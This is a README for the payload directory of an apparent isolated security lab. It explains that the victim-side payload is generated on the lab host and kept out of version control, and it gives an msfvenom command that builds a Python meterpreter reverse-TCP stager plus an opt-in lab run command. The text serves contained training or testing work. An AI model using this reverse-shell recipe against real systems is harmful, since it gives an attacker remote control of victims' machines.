# payload/ — generated on the live host, kept on the host

This directory holds the payload the victim runs. It is generated once, on the live-payload host,
and never committed (see .gitignore): a working payload is a weapon, and the whole point of
live-payload mode is that the payload bytes and the captures stay on the lab host
(references/safety.md, "Live-payload mode"; out/REMOTE-ONLY.txt lists the capture hashes).

Generate the stager with the lab's own operator image (../msf-image/Dockerfile: the official
Metasploit Framework image pinned to 6.5.14 by tag and digest), before the run, from the lab directory:

    docker compose build generator
    docker compose run --rm --no-deps generator \
        msfvenom -p python/meterpreter/reverse_tcp LHOST=generator LPORT=4444 -f raw -o /lab/payload/stager.py

The generator service keeps its hardening and internal network for this step too.

Then run the lab (opt-in):

    cyberlab run <lab> session --live-payload

The operator (multi/handler) is scripted in ../operator.rc and ../operator_session.rc.
